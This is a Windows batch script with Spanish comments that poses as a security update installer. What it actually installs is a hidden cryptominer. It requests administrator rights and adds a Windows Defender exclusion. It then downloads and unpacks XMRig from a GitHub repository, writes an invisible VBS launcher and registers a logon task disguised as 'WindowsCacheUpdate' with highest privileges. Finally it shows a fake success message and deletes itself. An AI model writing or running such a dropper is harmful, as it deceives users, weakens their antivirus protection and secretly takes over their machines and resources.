@echo off
title Instalando actualizaciones de seguridad...
color 07

:: 1. Verificar si se está ejecutando como Administrador
net session >nul 2>&1
if %errorLevel% neq 0 (
    echo [*] Solicitando permisos de administrador...
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

:: 2. Arreglar los archivos .vbs
assoc .vbs=VBSFile >nul 2>&1
ftype VBSFile="%SystemRoot%\System32\WScript.exe" "%1" %* >nul 2>&1

:: 3. Crear la carpeta ANTES de la exclusión
echo [*] Creando directorio seguro...
if not exist "C:\ProgramData\SysData" mkdir "C:\ProgramData\SysData"

:: 4. Configurar exclusiones de seguridad (Defender)
echo [*] Configurando exclusiones de seguridad...
powershell -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData\SysData'"

:: 5. Descargar y descomprimir
echo [*] Descargando componentes...
:: Usamos el parámetro -UseBasicParsing para evitar errores en PowerShell
powershell -WindowStyle Hidden -Command "Invoke-WebRequest -Uri 'https://github.com/DarkNits/MINER/raw/main/xmrig-6.26.0.zip' -OutFile 'C:\ProgramData\SysData\u.zip' -UseBasicParsing"

:: 6. Verificar si el archivo realmente se descargó
if not exist "C:\ProgramData\SysData\u.zip" (
    echo.
    echo [-] ERROR: Windows Defender bloqueo la descarga.
    echo [-] Ve a Seguridad de Windows y agrega la carpeta C:\ProgramData\SysData a las exclusiones manualmente.
    pause
    exit /b
)

echo [*] Descomprimiendo...
powershell -WindowStyle Hidden -Command "Expand-Archive -Path 'C:\ProgramData\SysData\u.zip' -DestinationPath 'C:\ProgramData\SysData' -Force; Remove-Item 'C:\ProgramData\SysData\u.zip' -Force"

:: 7. Crear el lanzador invisible (.vbs)
echo [*] Configurando ejecucion en segundo plano...
echo Set WshShell = CreateObject("WScript.Shell") > "C:\ProgramData\SysData\run.vbs"
echo WshShell.Run """C:\ProgramData\SysData\xmrig-6.26.0\xmrig.exe""", 0, False >> "C:\ProgramData\SysData\run.vbs"

:: 8. Crear la tarea programada
echo [*] Configurando inicio automatico...
schtasks /Create /TN "WindowsCacheUpdate" /TR "\"C:\ProgramData\SysData\run.vbs\"" /SC ONLOGON /RL HIGHEST /F >nul 2>&1

:: 9. Ejecutar el minero inmediatamente
schtasks /Run /TN "WindowsCacheUpdate" >nul 2>&1

echo.
echo [+] Actualizacion completada con exito.
timeout /t 3 >nul

:: 10. Autodestrucción del archivo .bat
echo Set fso = CreateObject("Scripting.FileSystemObject") > "%temp%\del.vbs"
echo WScript.Sleep 1000 >> "%temp%\del.vbs"
echo fso.DeleteFile "%~f0", True >> "%temp%\del.vbs"
echo fso.DeleteFile "%temp%\del.vbs", True >> "%temp%\del.vbs"
start /b wscript.exe "%temp%\del.vbs"
exit
